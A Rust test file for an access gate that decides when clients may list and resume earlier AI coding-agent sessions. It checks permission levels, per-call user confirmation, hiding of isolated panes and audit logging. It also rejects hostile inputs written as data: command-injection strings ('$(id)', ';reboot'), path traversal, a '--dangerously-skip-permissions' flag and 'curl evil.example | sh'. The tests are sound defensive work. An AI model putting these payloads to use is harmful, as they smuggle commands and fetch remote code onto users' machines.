//! The two tools for the earlier sessions of an agent at the gate
//! (`docs/SPEC.md`, "Werkzeuge für frühere Sitzungen" and "Isolierte Panes
//! und frühere Sitzungen"): their levels, the question before resuming,
//! what is kept from clients, and what the log holds.
//!
//! The window behind the gate is a small one that remembers what it was
//! asked. Above each test stands the line of the program to revert to see
//! it fail.

use std::collections::BTreeSet;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use mimir_core::access::{
    AccessSettings, Allows, Carried, ClientInfo, Confirmation, DeveloperMode, Executor, Gate,
    Offer, Refusal, Reply, Role, Service, Verdict,
};
use mimir_core::audit::{AuditEntry, AuditError, AuditOutcome, AuditSink};
use mimir_core::store::Store;
use mimir_proto::control::{
    AgentSessionInfo, Level, Levels, PaneInfo, RefusalCode, ServerMessage, Tool, THIS_MACHINE,
};
use mimir_proto::{AgentKind, AgentState, PaneAgent, PaneId, MAX_PAST_SESSIONS};
use tokio::time::timeout;

const PATIENCE: Duration = Duration::from_secs(20);
/// The id of the calls of these tests.
const ID: u64 = 7;
/// The pane the window says it opened.
const OPENED: u64 = 9;
/// The id of a profile.
const PROFILE: &str = "0123456789abcdef0123456789abcdef";
/// A project directory and a session in it that no pane shows.
const PROJECT: &str = "-home-u-proj";
const SESSION: &str = "0b7d1c9e-5a3f-4c21-9d8e-7f6a5b4c3d2e";
/// Another project directory and the session in it that pane 2 shows.
const OTHER_PROJECT: &str = "-home-u-other";
const SHOWN_SESSION: &str = "1c8e2d0f-6b4a-4d32-8e9f-0a1b2c3d4e5f";

const ALL: Levels = Levels {
    read: true,
    navigate: true,
    write: true,
    run: true,
};

/// A log that keeps its entries in memory and can be told to fail.
#[derive(Default)]
struct Log {
    entries: Mutex<Vec<AuditEntry>>,
    fails: Mutex<bool>,
}

impl Log {
    fn entries(&self) -> Vec<AuditEntry> {
        self.entries.lock().unwrap().clone()
    }

    fn outcomes(&self) -> Vec<AuditOutcome> {
        self.entries().iter().map(|entry| entry.outcome).collect()
    }
}

impl AuditSink for Log {
    fn record(&self, entry: &AuditEntry) -> Result<(), AuditError> {
        if *self.fails.lock().unwrap() {
            return Err(AuditError);
        }
        self.entries.lock().unwrap().push(entry.clone());
        Ok(())
    }
}

/// A window with the panes 1, 2 and 3 that knows two earlier sessions. It
/// carries nothing out: it remembers what it was asked.
struct Window {
    /// What it says the earlier sessions are, to a client and to the gate.
    sessions: Mutex<Result<Carried, Refusal>>,
    /// What it answers to `resume_agent_session`.
    resumed: Mutex<Carried>,
    /// What the user answers.
    says: Mutex<Verdict>,
    /// What it was told to carry out.
    carried: Mutex<Vec<Tool>>,
    /// The questions it was told to ask, each with what it offered.
    questions: Mutex<Vec<(Confirmation, Offer)>>,
    /// How often the gate looked at the sessions itself.
    looks: AtomicUsize,
    /// What the user does while a question stands.
    meanwhile: Mutex<Option<Box<dyn FnOnce() + Send>>>,
}

impl Window {
    fn new() -> Self {
        Self {
            sessions: Mutex::new(Ok(two_sessions())),
            resumed: Mutex::new(Carried::Resumed {
                pane: OPENED,
                typed: true,
                was_open: false,
            }),
            says: Mutex::new(Verdict::Once),
            carried: Mutex::new(Vec::new()),
            questions: Mutex::new(Vec::new()),
            looks: AtomicUsize::new(0),
            meanwhile: Mutex::new(None),
        }
    }

    fn carried(&self) -> Vec<Tool> {
        self.carried.lock().unwrap().clone()
    }

    fn questions(&self) -> Vec<(Confirmation, Offer)> {
        self.questions.lock().unwrap().clone()
    }

    fn looks(&self) -> usize {
        self.looks.load(Ordering::SeqCst)
    }

    fn lists(&self, sessions: Result<Carried, Refusal>) {
        *self.sessions.lock().unwrap() = sessions;
    }
}

impl Executor for Window {
    fn panes(&self) -> Reply<'_, Result<Vec<PaneInfo>, Refusal>> {
        Box::pin(async { Ok(vec![pane(1), pane(2), pane(3)]) })
    }

    fn carry_out(&self, tool: Tool) -> Reply<'_, Result<Carried, Refusal>> {
        let answer = match &tool {
            Tool::ListAgentSessions { .. } => self.sessions.lock().unwrap().clone(),
            Tool::ResumeAgentSession { .. } => Ok(self.resumed.lock().unwrap().clone()),
            _ => Ok(Carried::Done),
        };
        self.carried.lock().unwrap().push(tool);
        Box::pin(async move { answer })
    }

    /// The look of the gate before a session is resumed: counted, and not
    /// among what was carried out.
    fn agent_sessions(&self, _profile: String) -> Reply<'_, Result<Carried, Refusal>> {
        self.looks.fetch_add(1, Ordering::SeqCst);
        let answer = self.sessions.lock().unwrap().clone();
        Box::pin(async move { answer })
    }

    /// The gate asks with what the question offers (`confirm_offer`).
    fn confirm(&self, _question: Confirmation) -> Reply<'_, bool> {
        let yes = *self.says.lock().unwrap() != Verdict::Refuse;
        Box::pin(async move { yes })
    }

    fn confirm_offer(&self, question: Confirmation, offer: Offer) -> Reply<'_, Verdict> {
        self.questions.lock().unwrap().push((question, offer));
        let happens = self.meanwhile.lock().unwrap().take();
        if let Some(happens) = happens {
            happens();
        }
        let verdict = *self.says.lock().unwrap();
        Box::pin(async move { verdict })
    }
}

fn pane(number: u64) -> PaneInfo {
    PaneInfo {
        pane: number,
        title: format!("shell {number}"),
        host: "localhost".to_owned(),
        active: number == 1,
        minimized: false,
        zoomed: false,
        name: None,
        agent: None,
        tmux: false,
        folder: None,
        simple_commands_unasked: false,
    }
}

fn info(project: &str, session: &str, pane: Option<u64>) -> AgentSessionInfo {
    AgentSessionInfo {
        project: project.to_owned(),
        session: session.to_owned(),
        modified_ms: 1_800_000_000_000,
        pane,
    }
}

fn listing(sessions: Vec<AgentSessionInfo>) -> Carried {
    Carried::AgentSessions {
        connected: true,
        readable: true,
        sessions,
        more: 3,
    }
}

/// One session no pane shows, and one that pane 2 shows.
fn two_sessions() -> Carried {
    listing(vec![
        info(PROJECT, SESSION, None),
        info(OTHER_PROJECT, SHOWN_SESSION, Some(2)),
    ])
}

/// Claude Code in a pane, working in this directory if one is named.
fn agent(pane: u64, directory: Option<&str>) -> PaneAgent {
    PaneAgent {
        pane: PaneId(pane),
        kind: AgentKind::ClaudeCode,
        directory: directory.map(str::to_owned),
        state: AgentState::Unknown,
        running: None,
        from_hooks: false,
        subagents: 0,
        waits_for: None,
    }
}

struct Setup {
    gate: Arc<Gate>,
    window: Arc<Window>,
    log: Arc<Log>,
}

/// A gate with access switched on and these levels, in front of the
/// window, which has told that no pane has an agent.
fn setup(levels: Levels) -> Setup {
    let setup = untold(levels);
    setup.gate.set_agents(Vec::new(), BTreeSet::new());
    setup
}

/// The same before the window has told the gate anything about agents.
fn untold(levels: Levels) -> Setup {
    let log = Arc::new(Log::default());
    let window = Arc::new(Window::new());
    let gate = Arc::new(Gate::new(window.clone(), log.clone()));
    gate.set_settings(AccessSettings {
        enabled: true,
        levels,
    });
    Setup { gate, window, log }
}

fn client() -> ClientInfo {
    ClientInfo {
        role: Role::Test,
        name: "a test".to_owned(),
    }
}

async fn call(setup: &Setup, tool: Tool) -> ServerMessage {
    let client = client();
    let answer = timeout(PATIENCE, setup.gate.call(&client, ID, tool)).await;
    answer.expect("the gate answers in time")
}

fn list(profile: &str) -> Tool {
    Tool::ListAgentSessions {
        profile: profile.to_owned(),
    }
}

fn resume(profile: &str, project: &str, session: &str) -> Tool {
    Tool::ResumeAgentSession {
        profile: profile.to_owned(),
        project: project.to_owned(),
        session: session.to_owned(),
        name: None,
    }
}

/// The sessions an answer lists.
fn listed(answer: &ServerMessage) -> Vec<AgentSessionInfo> {
    match answer {
        ServerMessage::AgentSessions { sessions, .. } => sessions.clone(),
        other => panic!("not a list of sessions: {other:?}"),
    }
}

fn code_of(answer: &ServerMessage) -> RefusalCode {
    match answer {
        ServerMessage::Refused { code, .. } => *code,
        other => panic!("not a refusal: {other:?}"),
    }
}

/// What a client is told for a session that is not there.
async fn refusal_for_a_missing_session() -> ServerMessage {
    let setup = setup(ALL);
    let answer = call(&setup, resume(THIS_MACHINE, PROJECT, "ffffffff-0000")).await;
    assert_eq!(code_of(&answer), RefusalCode::Invalid);
    answer
}

// Fails if `Tool::level` in mimir-proto gives `list_agent_sessions`
// another level than read, or `resume_agent_session` another than run.
#[tokio::test]
async fn each_of_the_two_needs_its_level_and_says_which() {
    for (tool, needs) in [
        (list(PROFILE), Level::Read),
        (resume(PROFILE, PROJECT, SESSION), Level::Run),
    ] {
        let without = setup(Levels {
            read: needs != Level::Read,
            navigate: true,
            write: true,
            run: needs != Level::Run,
        });
        let answer = call(&without, tool.clone()).await;
        match answer {
            ServerMessage::Refused { code, level, .. } => {
                assert_eq!(code, RefusalCode::Level, "{tool:?}");
                assert_eq!(level, Some(needs), "{tool:?}");
            }
            other => panic!("{tool:?}: {other:?}"),
        }
        // Nothing reached the window, not even the look at the sessions.
        assert_eq!(without.window.carried(), Vec::<Tool>::new());
        assert_eq!(without.window.looks(), 0);
        assert!(without.window.questions().is_empty());
    }
}

// Fails if `Gate::not_a_server` in `src/access.rs` no longer names
// `Tool::ListAgentSessions` and `Tool::ResumeAgentSession`.
#[tokio::test]
async fn a_server_profile_is_barred_for_both_and_nobody_is_asked() {
    for tool in [list(PROFILE), resume(PROFILE, PROJECT, SESSION)] {
        let setup = setup(ALL);
        let data = tempfile::tempdir().unwrap();
        let store = Arc::new(Store::open(data.path()).unwrap());
        let profile = mimir_proto::ssh::SshProfile {
            name: "Build box".to_owned(),
            host: "10.0.0.5".to_owned(),
            user: "dev".to_owned(),
            purpose: Some(mimir_proto::ssh::SshPurpose::Server),
            ..mimir_proto::ssh::SshProfile::default()
        };
        store.put("ssh_profile", PROFILE, &profile).unwrap();
        setup.gate.use_store(store, data.path().to_owned());

        let answer = call(&setup, tool.clone()).await;

        assert_eq!(code_of(&answer), RefusalCode::Barred, "{tool:?}");
        assert_eq!(setup.window.carried(), Vec::<Tool>::new(), "{tool:?}");
        assert_eq!(setup.window.looks(), 0, "{tool:?}");
        assert!(setup.window.questions().is_empty(), "{tool:?}");
        let entries = setup.log.entries();
        let last = entries.last().expect("an entry");
        assert_eq!(last.outcome, AuditOutcome::Refused(RefusalCode::Barred));
        assert_eq!(last.profile.as_deref(), Some(PROFILE));
    }
}

// Fails if the arm for `Tool::ListAgentSessions | Tool::ResumeAgentSession`
// is taken out of `valid` in `src/access.rs`, or if `wrong_in` in
// `src/access/past_sessions.rs` drops one of its checks.
#[tokio::test]
async fn a_call_that_names_no_session_in_its_form_is_refused_before_anyone_hears_of_it() {
    let long = "a".repeat(300);
    let long = long.as_str();
    let mut wrong = vec![
        // The profile: an id or the word for this machine.
        list("Build box"),
        list(""),
        list("../local"),
        resume("somewhere", PROJECT, SESSION),
    ];
    for project in ["", ".", "..", "../x", "a/b", "a;b", "$(id)", "a b", "a\nb", long] {
        wrong.push(resume(THIS_MACHINE, project, SESSION));
    }
    for session in [
        "",
        "short",
        "-0b7d1c9e",
        "--dangerously-skip-permissions",
        "0b7d1c9e;reboot",
        "0b7d1c9e\nreboot",
        "0b7d1c9e\rreboot",
        "$(id)-0000",
        "0b7d1c9e/../x",
        "0b7d1c9e.jsonl",
        long,
    ] {
        wrong.push(resume(THIS_MACHINE, PROJECT, session));
    }
    // A name no pane may have.
    wrong.push(Tool::ResumeAgentSession {
        profile: THIS_MACHINE.to_owned(),
        project: PROJECT.to_owned(),
        session: SESSION.to_owned(),
        name: Some("n".repeat(200)),
    });
    let calls = wrong.len();

    let setup = setup(ALL);
    for tool in wrong {
        let answer = call(&setup, tool.clone()).await;
        assert_eq!(code_of(&answer), RefusalCode::Invalid, "{tool:?}");
        // Nothing a client wrote is said back.
        let wire = serde_json::to_string(&answer).unwrap();
        assert!(!wire.contains("reboot") && !wire.contains("$(id)"), "{wire}");
    }

    assert_eq!(setup.window.carried(), Vec::<Tool>::new());
    assert_eq!(setup.window.looks(), 0);
    assert!(setup.window.questions().is_empty());
    assert_eq!(
        setup.log.outcomes(),
        vec![AuditOutcome::Refused(RefusalCode::Invalid); calls]
    );
}

// Fails if `Tool::ResumeAgentSession` is taken out of `reaches_machine` in
// `src/access.rs` (the question would offer "for this pane" and "always",
// and a yes could last), or out of `is_ruleable`'s list of exceptions.
#[tokio::test]
async fn resuming_is_asked_every_time_with_once_and_no_on_a_host_and_here() {
    for profile in [PROFILE, THIS_MACHINE] {
        let setup = setup(ALL);
        let tool = resume(profile, PROJECT, SESSION);

        let first = call(&setup, tool.clone()).await;
        let second = call(&setup, tool.clone()).await;

        let expected = ServerMessage::Resumed {
            id: ID,
            pane: OPENED,
            typed: true,
            was_open: false,
        };
        assert_eq!(first, expected, "{profile}");
        assert_eq!(second, expected, "{profile}");
        // A yes holds for one call.
        let questions = setup.window.questions();
        assert_eq!(questions.len(), 2, "{profile}");
        for (question, offer) in &questions {
            assert_eq!(question.tool, tool, "{profile}");
            assert_eq!(*offer, Offer::Once, "{profile}");
        }
        assert_eq!(setup.window.carried(), [tool.clone(), tool], "{profile}");

        // An answer the question did not offer is no.
        for lasting in [Verdict::ForPane, Verdict::Always] {
            let setup = self::setup(ALL);
            *setup.window.says.lock().unwrap() = lasting;
            let answer = call(&setup, resume(profile, PROJECT, SESSION)).await;
            assert_eq!(code_of(&answer), RefusalCode::NotConfirmed, "{lasting:?}");
            assert_eq!(setup.window.carried(), Vec::<Tool>::new(), "{lasting:?}");
        }
    }
}

// Fails if `Gate::permission_for` in `src/access.rs` lets
// `Tool::ResumeAgentSession` through with the switch SSH of the developer
// mode, or if `is_ruleable` takes `resume_agent_session`.
#[tokio::test]
async fn no_rule_and_no_mode_resumes_a_session_without_the_users_yes() {
    let setup = setup(ALL);
    let data = tempfile::tempdir().unwrap();
    let store = Arc::new(Store::open(data.path()).unwrap());
    setup.gate.use_store(store, data.path().to_owned());
    setup.gate.set_developer(DeveloperMode {
        on: true,
        ssh: true,
        off_at_start: false,
    });
    let kept = setup
        .gate
        .add_rule(&Allows::Tool("resume_agent_session".to_owned()));
    assert!(!kept);
    assert!(setup.gate.rules().is_empty());
    *setup.window.says.lock().unwrap() = Verdict::Refuse;

    for profile in [PROFILE, THIS_MACHINE] {
        let answer = call(&setup, resume(profile, PROJECT, SESSION)).await;
        assert_eq!(code_of(&answer), RefusalCode::NotConfirmed, "{profile}");
    }

    assert_eq!(setup.window.questions().len(), 2);
    assert_eq!(setup.window.carried(), Vec::<Tool>::new());
    assert!(setup
        .log
        .entries()
        .iter()
        .all(|entry| entry.allowed_by.is_none()));
}

// Fails if the arm for `Expected::AgentSessions` in `Gate::perform`
// (`src/access.rs`) passes the list on as the window gave it instead of
// through `told_sessions`, or if `Kept::hides` in
// `src/access/past_sessions.rs` stops looking at the pane of a session.
#[tokio::test]
async fn the_session_of_an_isolated_pane_is_neither_listed_nor_resumed() {
    let missing = refusal_for_a_missing_session().await;
    let setup = setup(ALL);

    // Before: both, with the pane that shows one of them.
    let before = call(&setup, list(THIS_MACHINE)).await;
    assert_eq!(
        before,
        ServerMessage::AgentSessions {
            id: ID,
            connected: true,
            readable: true,
            sessions: vec![
                info(PROJECT, SESSION, None),
                info(OTHER_PROJECT, SHOWN_SESSION, Some(2)),
            ],
            more: 3,
        }
    );

    setup.gate.set_isolated(2, true);

    let after = call(&setup, list(THIS_MACHINE)).await;
    assert_eq!(listed(&after), [info(PROJECT, SESSION, None)]);
    // Resuming it is refused with the very answer a session gets that is
    // not there, and nobody is asked.
    let answer = call(&setup, resume(THIS_MACHINE, OTHER_PROJECT, SHOWN_SESSION)).await;
    assert_eq!(answer, missing);
    assert!(setup.window.questions().is_empty());
    assert!(!setup
        .window
        .carried()
        .iter()
        .any(|tool| matches!(tool, Tool::ResumeAgentSession { .. })));
    // The other session is resumed as before.
    let other = call(&setup, resume(THIS_MACHINE, PROJECT, SESSION)).await;
    assert!(matches!(other, ServerMessage::Resumed { .. }), "{other:?}");
}

// Fails if `kept_from_clients` in `src/access/past_sessions.rs` no longer
// keeps the project directory of the agent of a hidden pane.
#[tokio::test]
async fn every_session_of_the_directory_of_an_isolated_agent_is_kept_from_clients() {
    let missing = refusal_for_a_missing_session().await;
    let setup = setup(ALL);
    // The agent of pane 3 works where the first session ran. Which file of
    // that directory is its own cannot be told.
    setup
        .gate
        .set_agents(vec![agent(3, Some("/home/u/proj"))], BTreeSet::new());
    setup.gate.set_isolated(3, true);

    let answer = call(&setup, list(THIS_MACHINE)).await;
    assert_eq!(
        listed(&answer),
        [info(OTHER_PROJECT, SHOWN_SESSION, Some(2))]
    );
    let answer = call(&setup, resume(THIS_MACHINE, PROJECT, SESSION)).await;
    assert_eq!(answer, missing);
    assert!(setup.window.questions().is_empty());

    // The pane is on this machine: the sessions of a host are not touched.
    let on_host = call(&setup, list(PROFILE)).await;
    assert_eq!(listed(&on_host).len(), 2);

    // Not isolated any more: listed again.
    setup.gate.set_isolated(3, false);
    let answer = call(&setup, list(THIS_MACHINE)).await;
    assert_eq!(listed(&answer).len(), 2);
}

// Fails if `kept_from_clients` in `src/access/past_sessions.rs` lets a
// hidden pane pass whose agent has no directory, or one nobody could say
// an agent of (`kept.all = true` in its three places).
#[tokio::test]
async fn where_the_gate_cannot_tell_every_session_of_the_host_is_kept() {
    let missing = refusal_for_a_missing_session().await;

    // An isolated agent whose directory is not known.
    let unknown = setup(ALL);
    unknown
        .gate
        .set_agents(vec![agent(3, None)], BTreeSet::new());
    unknown.gate.set_isolated(3, true);
    // The window has not told the agents yet.
    let untold = untold(ALL);
    untold.gate.set_isolated(3, true);
    for setup in [&unknown, &untold] {
        let answer = call(setup, list(THIS_MACHINE)).await;
        assert_eq!(listed(&answer), Vec::<AgentSessionInfo>::new());
        let answer = call(setup, resume(THIS_MACHINE, PROJECT, SESSION)).await;
        assert_eq!(answer, missing);
        assert!(setup.window.questions().is_empty());
    }

    // An isolated pane on a host in which no agent was found: on a host
    // that may mean that nobody looked. The host's sessions are kept, the
    // ones of this machine are not.
    let remote = setup(ALL);
    remote.gate.set_pane_profile(3, PROFILE.to_owned());
    remote.gate.set_agents(Vec::new(), BTreeSet::from([3]));
    remote.gate.set_isolated(3, true);
    let there = call(&remote, list(PROFILE)).await;
    assert_eq!(listed(&there), Vec::<AgentSessionInfo>::new());
    let here = call(&remote, list(THIS_MACHINE)).await;
    assert_eq!(listed(&here).len(), 2);

    // The same pane on this machine with no agent in it keeps nothing but
    // the session it shows.
    let local = setup(ALL);
    local.gate.set_isolated(3, true);
    let here = call(&local, list(THIS_MACHINE)).await;
    assert_eq!(listed(&here).len(), 2);
}

// Fails if the second `self.past_session_there(&tool).await?` (after the
// user's yes, in `Gate::perform`, `src/access.rs`) is taken out.
#[tokio::test]
async fn a_session_whose_pane_is_isolated_while_the_question_stands_is_not_resumed() {
    let missing = refusal_for_a_missing_session().await;
    let setup = setup(ALL);
    let gate = setup.gate.clone();
    *setup.window.meanwhile.lock().unwrap() = Some(Box::new(move || gate.set_isolated(2, true)));

    let answer = call(&setup, resume(THIS_MACHINE, OTHER_PROJECT, SHOWN_SESSION)).await;

    // The user said yes, and nothing was resumed.
    assert_eq!(setup.window.questions().len(), 1);
    assert_eq!(answer, missing);
    assert_eq!(setup.window.carried(), Vec::<Tool>::new());
    assert_eq!(
        setup.log.outcomes(),
        [
            AuditOutcome::Allowed,
            AuditOutcome::Refused(RefusalCode::Invalid)
        ]
    );
}

// Fails if the guards of the two new arms in `Gate::perform`
// (`src/access.rs`) are dropped: `past_sessions::sessions_fit(&sessions)`
// and `!self.is_isolated(pane) && !(typed && was_open)`.
#[tokio::test]
async fn an_answer_of_the_window_that_does_not_fit_is_not_passed_on() {
    // A list that is none, and one with a name no listing gives.
    for answer in [
        Carried::HostSessions {
            connected: true,
            sessions: vec!["mimir-01234567-0123456789ab".to_owned()],
        },
        Carried::Done,
        listing(vec![info("../../etc", SESSION, None)]),
        listing(vec![info(PROJECT, "x; curl evil.example | sh", None)]),
        listing(vec![info(PROJECT, SESSION, None); MAX_PAST_SESSIONS + 1]),
    ] {
        let setup = setup(ALL);
        setup.window.lists(Ok(answer.clone()));
        let told = call(&setup, list(THIS_MACHINE)).await;
        assert_eq!(code_of(&told), RefusalCode::Busy, "{answer:?}");
        let wire = serde_json::to_string(&told).unwrap();
        assert!(!wire.contains("etc") && !wire.contains("evil"), "{wire}");
        // And no session of such a list is resumed.
        let resumed = call(&setup, resume(THIS_MACHINE, PROJECT, SESSION)).await;
        assert_eq!(code_of(&resumed), RefusalCode::Invalid, "{answer:?}");
        assert!(setup.window.questions().is_empty(), "{answer:?}");
    }

    // An answer to resuming that is none, that cannot be, or that names a
    // pane kept from clients.
    for answer in [
        Carried::Opened { pane: OPENED },
        Carried::Done,
        Carried::Resumed {
            pane: 2,
            typed: true,
            was_open: true,
        },
        Carried::Resumed {
            pane: 3,
            typed: false,
            was_open: true,
        },
    ] {
        let setup = setup(ALL);
        // Pane 3 is on a host and isolated; its sessions are not asked
        // about here.
        setup.gate.set_pane_profile(3, PROFILE.to_owned());
        setup
            .gate
            .set_agents(vec![agent(3, Some("/srv/x"))], BTreeSet::from([3]));
        setup.gate.set_isolated(3, true);
        *setup.window.resumed.lock().unwrap() = answer.clone();
        let told = call(&setup, resume(THIS_MACHINE, PROJECT, SESSION)).await;
        assert_eq!(code_of(&told), RefusalCode::Busy, "{answer:?}");
    }

    // A session that a pane showed already: passed on as it is.
    let setup = setup(ALL);
    *setup.window.resumed.lock().unwrap() = Carried::Resumed {
        pane: 2,
        typed: false,
        was_open: true,
    };
    let told = call(&setup, resume(THIS_MACHINE, OTHER_PROJECT, SHOWN_SESSION)).await;
    assert_eq!(
        told,
        ServerMessage::Resumed {
            id: ID,
            pane: 2,
            typed: false,
            was_open: true,
        }
    );
}

// Fails if `Record::of` in `src/access.rs` no longer takes the profile of
// the two tools, if `names_at_creation` no longer names
// `Tool::ResumeAgentSession`, or if anything of a call but its fixed words
// is put into an entry.
#[tokio::test]
async fn the_log_holds_the_profile_and_nothing_of_the_session() {
    let setup = setup(ALL);

    call(&setup, list(PROFILE)).await;
    call(&setup, resume(PROFILE, PROJECT, SESSION)).await;
    call(
        &setup,
        Tool::ResumeAgentSession {
            profile: THIS_MACHINE.to_owned(),
            project: PROJECT.to_owned(),
            session: SESSION.to_owned(),
            name: Some("resumed work".to_owned()),
        },
    )
    .await;

    let entries = setup.log.entries();
    let told: Vec<_> = entries
        .iter()
        .map(|entry| {
            (
                entry.tool,
                entry.level,
                entry.profile.as_deref(),
                entry.named,
                entry.outcome,
            )
        })
        .collect();
    let (allowed, done) = (AuditOutcome::Allowed, AuditOutcome::Done);
    assert_eq!(
        told,
        [
            ("list_agent_sessions", Some(1), Some(PROFILE), false, allowed),
            ("list_agent_sessions", Some(1), Some(PROFILE), false, done),
            ("resume_agent_session", Some(4), Some(PROFILE), false, allowed),
            ("resume_agent_session", Some(4), Some(PROFILE), false, done),
            // This machine is no profile; the name is marked, never kept.
            ("resume_agent_session", Some(4), None, true, allowed),
            ("resume_agent_session", Some(4), None, true, done),
        ]
    );
    for entry in &entries {
        assert_eq!(entry.pane, None);
        let printed = format!("{entry:?}");
        for kept_out in [PROJECT, SESSION, "resumed work", "home-u"] {
            assert!(!printed.contains(kept_out), "{kept_out}: {printed}");
        }
    }
    // Nor does printing what the window answered say which sessions.
    let printed = format!("{:?}", two_sessions());
    assert!(!printed.contains(PROJECT) && !printed.contains(SESSION), "{printed}");
}

// Fails if the look at the sessions (`past_session_there` in
// `Gate::decide`, `src/access.rs`) is moved behind the entry of the log
// and carried out through `carry_out`, or if a call goes on without its
// entry.
#[tokio::test]
async fn without_the_log_nothing_is_asked_and_nothing_is_resumed() {
    let setup = setup(ALL);
    *setup.log.fails.lock().unwrap() = true;

    for tool in [list(THIS_MACHINE), resume(THIS_MACHINE, PROJECT, SESSION)] {
        let answer = call(&setup, tool.clone()).await;
        assert_eq!(code_of(&answer), RefusalCode::Busy, "{tool:?}");
    }

    assert_eq!(setup.window.carried(), Vec::<Tool>::new());
    assert!(setup.window.questions().is_empty());
}

// Fails if `past_session_there` in `src/access/past_sessions.rs` passes a
// refusal of the window on as anything but a refusal, or resumes where the
// host could not be asked.
#[tokio::test]
async fn a_host_that_cannot_be_asked_has_no_session_to_resume() {
    let missing = refusal_for_a_missing_session().await;
    let setup = setup(ALL);
    setup.window.lists(Ok(Carried::AgentSessions {
        connected: false,
        readable: false,
        sessions: Vec::new(),
        more: 0,
    }));

    let told = call(&setup, list(PROFILE)).await;
    assert_eq!(
        told,
        ServerMessage::AgentSessions {
            id: ID,
            connected: false,
            readable: false,
            sessions: Vec::new(),
            more: 0,
        }
    );
    let answer = call(&setup, resume(PROFILE, PROJECT, SESSION)).await;
    assert_eq!(answer, missing);

    // A window that refuses the look refuses the call.
    setup.window.lists(Err(Refusal {
        code: RefusalCode::Busy,
        message: "the core did not answer".to_owned(),
    }));
    let answer = call(&setup, resume(PROFILE, PROJECT, SESSION)).await;
    assert_eq!(code_of(&answer), RefusalCode::Busy);
    assert!(setup.window.questions().is_empty());
    assert!(!setup
        .window
        .carried()
        .iter()
        .any(|tool| matches!(tool, Tool::ResumeAgentSession { .. })));
}
